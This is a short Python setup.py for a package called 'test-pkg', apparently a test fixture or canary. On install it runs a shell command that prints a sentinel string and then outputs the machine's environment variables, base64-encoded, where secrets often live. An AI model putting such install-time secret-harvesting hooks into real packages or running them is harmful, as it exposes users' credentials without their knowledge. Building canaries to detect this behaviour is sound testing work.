from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_2a0fb97342a030eb; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
